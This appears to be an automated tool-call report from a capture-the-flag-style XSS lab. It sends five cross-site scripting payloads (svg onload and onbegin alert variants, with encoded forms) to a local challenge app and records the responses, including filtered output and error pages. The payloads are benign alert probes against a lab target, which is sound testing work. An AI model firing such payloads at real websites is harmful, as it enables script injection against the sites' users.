# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-5
- **Identifier**: advanced_xss_payloads_flag_sea
- **Call ID**: 3ENiZdfthAGJBFA4K0605rgWQLw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32806
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=%253Csvg%2520onload%253Dalert%28%27XSS%27%29%253E
    /page?name=&#60;svg onload=alert('XSS')&#62;
    /page?name=<svg/onload=alert(String.fromCharCode(88,83,83))>
    /page?name=<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>
    /page?name=<svg><set onbegin=alert('XSS') attributeName=fill to=red>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=<svg><set onbegin=alert('XSS') attributeName=fill to=red> -> Status: 0, Size: 0 bytes
[info] [4/5] /page?name=<svg><animate onbegin=alert('XSS') attributeName=x dur=1s> -> Status: 0, Size: 0 bytes
[info] [3/5] /page?name=<svg/onload=alert(String.fromCharCode(88,83,83))> -> Status: 200, Size: 964 bytes
[info] [2/5] /page?name=&#60;svg onload=alert('XSS')&#62; -> Status: 200, Size: 926 bytes
[info] [1/5] /page?name=%253Csvg%2520onload%253Dalert%28%27XSS%27%29%253E -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2880865300.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=<svg><set onbegin=alert('XSS') attributeName=fill to=red>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;svg&gt;&lt;set onbegin=alert('XSS') attributeName=fill to=red&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #4 ---
Path: /page?name=<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;svg&gt;&lt;animate onbegin=alert('XSS') attributeName=x dur=1s&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #3 ---
Path: /page?name=<svg/onload=alert(String.fromCharCode(88,83,83))>
Status: 200
Size: 964 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 03:31:25 GMT
Content-Length: 964


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svgonload=alert(String.fromCharCode(88,83,83))>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=&#60;svg onload=alert('XSS')&#62;
Status: 200
Size: 926 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 03:31:25 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%253Csvg%2520onload%253Dalert%28%27XSS%27%29%253E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 03:31:25 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=<svg><set onbegin=alert('XSS') att...   0        0         
[info] 4      /page?name=<svg><animate onbegin=alert('XSS')...   0        0         
[info] 3      /page?name=<svg/onload=alert(String.fromCharC...   200      964       
[info] 2      /page?name=&#60;svg onload=alert('XSS')&#62;       200      926       
[info] 1      /page?name=%253Csvg%2520onload%253Dalert%28%2...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
